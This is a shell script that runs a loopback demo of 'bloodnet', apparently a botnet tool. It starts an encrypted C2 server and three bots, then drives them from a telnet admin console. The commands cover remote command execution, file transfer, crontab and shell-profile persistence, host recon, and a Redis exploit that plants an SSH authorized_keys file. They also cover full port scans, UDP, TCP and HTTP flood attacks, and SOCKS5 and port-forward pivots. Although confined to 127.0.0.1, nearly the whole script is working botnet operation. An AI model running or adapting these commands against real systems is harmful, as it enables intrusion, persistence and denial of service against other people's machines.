#!/bin/sh
# Full loopback demo of bloodnet: encrypted C2, telnet admin, 3 bots, every module.
# Nothing leaves 127.0.0.1. Takes ~55 seconds.
set -eu
cd "$(dirname "$0")"
BIN=${BIN:-./bloodnet}
C2_PORT=${C2_PORT:-4444}
ADMIN_PORT=${ADMIN_PORT:-2323}
ADMIN_PW=${ADMIN_PW:-s3cret-admin}
LAB=$PWD/lab
REMOTE=$LAB/remote
SLEEP=${DEMO_SLEEP_SCALE:-1}

rm -rf "$LAB"
mkdir -p "$LAB/ops" "$LAB/remote" "$LAB/www" "$LAB/redis" "$LAB/home/w1/bin" "$LAB/home/w2/bin" "$LAB/home/w3/bin"
printf 'bloodnet payload v1\nline two\n' > "$LAB/ops/payload.txt"
printf 'hello through the encrypted botnet\n' > "$LAB/ops/hello.txt"
printf '<h1>bloodnet pivot works</h1>\n' > "$LAB/www/index.html"
PSK=$(od -An -N32 -tx1 /dev/urandom | tr -d ' \n')
printf '%s' "$PSK" > "$LAB/psk.hex"

# Fake crontab for the persistence vector (keeps everything inside the sandbox HOME).
for h in w1 w2 w3; do
  cat > "$LAB/home/$h/bin/crontab" <<'EOF'
#!/bin/sh
STORE="$HOME/.fake-crontab"
if [ "$1" = "-l" ]; then [ -f "$STORE" ] && cat "$STORE" || exit 1; else cat > "$STORE"; fi
EOF
  chmod +x "$LAB/home/$h/bin/crontab"
done
ssh-keygen -q -t ed25519 -N '' -C 'bloodnet-demo' -f "$LAB/demo_key"
cp "$LAB/demo_key.pub" "$LAB/pubkey.txt"

# Vulnerable Redis 6.2.20 on 127.0.0.1:6399 (reuse if one is already listening).
STARTED_REDIS=""
if ! ss -ltn 2>/dev/null | grep -q '127.0.0.1:6399'; then
  REDIS_BIN=""
  if [ -x ./tools/redis-server-6.2.20 ]; then REDIS_BIN=./tools/redis-server-6.2.20
  elif command -v redis-server >/dev/null 2>&1; then REDIS_BIN=$(command -v redis-server); fi
  if [ -n "$REDIS_BIN" ]; then
    "$REDIS_BIN" --port 6399 --bind 127.0.0.1 --protected-mode no --save '' --appendonly no \
      --dir "$LAB/redis" --dbfilename dump.rdb > "$LAB/redis.log" 2>&1 &
    STARTED_REDIS=$!
    sleep 0.4
  else
    echo "note: no redis-server found (put Redis 6.x at tools/redis-server-6.2.20 or install redis-server); redis demo skipped" >&2
  fi
fi

# Loopback targets for the attack engines.
python3 tools/udp_sink.py --port 19001 --duration 150 > "$LAB/udp_sink.log" 2>&1 &
python3 tools/tcp_sink.py --port 19002 --workers 2 --duration 150 > "$LAB/tcp_sink.log" 2>&1 &
python3 tools/http_sink.py --port 19003 --duration 150 > "$LAB/http_sink.log" 2>&1 &
( cd "$LAB/www" && exec timeout 150 python3 -m http.server 18080 --bind 127.0.0.1 > "$LAB/httpd.log" 2>&1 ) &
sleep 1.0

# C2 server: stdin is just a keep-alive; the operator drives it over telnet.
( sleep 150 | "$BIN" server --listen "127.0.0.1:$C2_PORT" --admin "127.0.0.1:$ADMIN_PORT" --password "$ADMIN_PW" --psk "$PSK" > "$LAB/server.log" 2>&1 ) &
sleep 0.4

HOME=$LAB/home/w1 STEALTH_CRONTAB=$LAB/home/w1/bin/crontab "$BIN" bot --c2 "127.0.0.1:$C2_PORT" --id w1 --psk "$PSK" > "$LAB/bot-w1.log" 2>&1 &
BOT1=$!
HOME=$LAB/home/w2 STEALTH_CRONTAB=$LAB/home/w2/bin/crontab "$BIN" bot --c2 "127.0.0.1:$C2_PORT" --id w2 --psk "$PSK" > "$LAB/bot-w2.log" 2>&1 &
BOT2=$!
HOME=$LAB/home/w3 STEALTH_CRONTAB=$LAB/home/w3/bin/crontab "$BIN" bot --c2 "127.0.0.1:$C2_PORT" --id w3 --psk "$PSK" > "$LAB/bot-w3.log" 2>&1 &
BOT3=$!
sleep 0.8

# Operator session over the telnet admin console.
python3 telnet_client.py "$ADMIN_PORT" "$ADMIN_PW" \
  'help' \
  'list' \
  'all id -un; uname -sr; echo hi-from-$(hostname)-$$' 'SLEEP 0.5' \
  "put w1 $LAB/ops/payload.txt $REMOTE/payload.txt" \
  "put w2 $LAB/ops/hello.txt $REMOTE/hello.txt" 'SLEEP 0.5' \
  "get w2 $REMOTE/hello.txt $LAB/ops/hello.roundtrip.txt" 'SLEEP 0.5' \
  'harden w1' 'SLEEP 0.4' \
  'persist w1' 'SLEEP 0.6' \
  'exec w1 find $HOME -type f | sort' 'SLEEP 0.4' \
  'unpersist w1' 'SLEEP 0.6' \
  'exec w1 find $HOME -type f | sort' 'SLEEP 0.4' \
  'recon w2' 'SLEEP 2.5' \
  'redis w1 127.0.0.1:6399 probe' 'SLEEP 0.5' \
  "redis w1 127.0.0.1:6399 keys $LAB/redis/authorized_keys $LAB/pubkey.txt" 'SLEEP 0.7' \
  'scan w1 127.0.0.1 1 65535' 'SLEEP 1.8' \
  'attack w1 udp 127.0.0.1:19001 2 512' 'SLEEP 2.8' \
  'attack w1 tcp 127.0.0.1:19002 2 512' 'SLEEP 3.2' \
  'attack w1 http 127.0.0.1:19003 / 2 16 8' 'SLEEP 3.2' \
  'socks w1 127.0.0.1:11180' 'SLEEP 0.5' \
  'forward w1 127.0.0.1:19190 127.0.0.1:18080' 'SLEEP 0.6' \
  'SLEEP 6.0' \
  'kill w1' 'SLEEP 0.5' \
  'list' 'SLEEP 0.3' \
  'shutdown' > "$LAB/telnet-transcript.txt" &
TELNET_PID=$!

# Poll the pivots until each answers once (they come up mid-session); never clobber a success.
: > "$LAB/ops/socks_curl.txt"; : > "$LAB/ops/fwd_curl.txt"
(
  for i in $(seq 1 140); do
    if [ ! -s "$LAB/ops/socks_curl.txt" ] && curl -fsS --max-time 1 --socks5-hostname 127.0.0.1:11180 http://127.0.0.1:18080/index.html > "$LAB/ops/socks.tmp" 2>/dev/null; then mv "$LAB/ops/socks.tmp" "$LAB/ops/socks_curl.txt"; fi
    if [ ! -s "$LAB/ops/fwd_curl.txt" ] && curl -fsS --max-time 1 http://127.0.0.1:19190/index.html > "$LAB/ops/fwd.tmp" 2>/dev/null; then mv "$LAB/ops/fwd.tmp" "$LAB/ops/fwd_curl.txt"; fi
    sleep 0.7
  done
) &
PROBE_PID=$!
wait $TELNET_PID || true
sleep 0.6
kill $PROBE_PID 2>/dev/null || true

kill $BOT1 $BOT2 $BOT3 2>/dev/null || true
# Stop pivot children spawned by the bot (pattern is absent from this script's own argv).
pkill -f "bloodnet proxy socks5 127.0.0.1:11180" 2>/dev/null || true
pkill -f "bloodnet proxy forward 127.0.0.1:19190" 2>/dev/null || true
if [ -n "$STARTED_REDIS" ]; then kill "$STARTED_REDIS" 2>/dev/null || true; fi
wait 2>/dev/null || true

echo "===== ADMIN TELNET TRANSCRIPT (selected) ====="
grep -E '^RAW_FIRST_16|bloodnet admin console|password: |admin authenticated|^bloodnet> |^\[>\] |^\[<\] |^OPEN |^summary:|^elapsed=|^redis |^harden:|^persist:|^unpersist:|^socks5 pivot|^forwarder |^  (w1|w2|w3|[0-9]+ bot)|disconnected|server: stopped|^uid=|^hi-from' "$LAB/telnet-transcript.txt" | head -120
echo "===== BOT-REPORTED RECON (from w2, head) ====="
awk '/^\[<\] w2 #[0-9]+ ok$/ && flag==1 {print; next} /^\[<\] w2 #[0-9]+ ok$/ {flag=1}' "$LAB/telnet-transcript.txt" | head -30 || true
grep -E '^host:|^user:|listening_tcp|sudo' "$LAB/telnet-transcript.txt" | head -10 || true
echo "===== PIVOT CURLS ====="
echo "socks: $(cat "$LAB/ops/socks_curl.txt" 2>/dev/null || echo FAILED)"
echo "fwd:   $(cat "$LAB/ops/fwd_curl.txt" 2>/dev/null || echo FAILED)"
echo "===== FILES ====="
ls -l "$REMOTE" "$LAB/ops"
cmp "$LAB/ops/hello.txt" "$LAB/ops/hello.roundtrip.txt" && echo "ROUNDTRIP IDENTICAL"
echo "--- redis written authorized_keys ---"
ssh-keygen -l -f "$LAB/redis/authorized_keys" 2>&1 | head -2
echo "===== SINK SUMMARIES ====="
tail -1 "$LAB/udp_sink.log"; tail -1 "$LAB/tcp_sink.log"; tail -1 "$LAB/http_sink.log"
echo "===== PERSISTED FILES BEFORE unpersist (from transcript) ====="
grep -E '/home/w1/\.(bashrc|profile)|systemd/user|autostart|crontab\.line|fake-crontab' "$LAB/telnet-transcript.txt" | sort -u | head -20
echo "===== BOT LOGS ====="
for f in "$LAB"/bot-*.log; do echo "--- $f"; cat "$f"; done
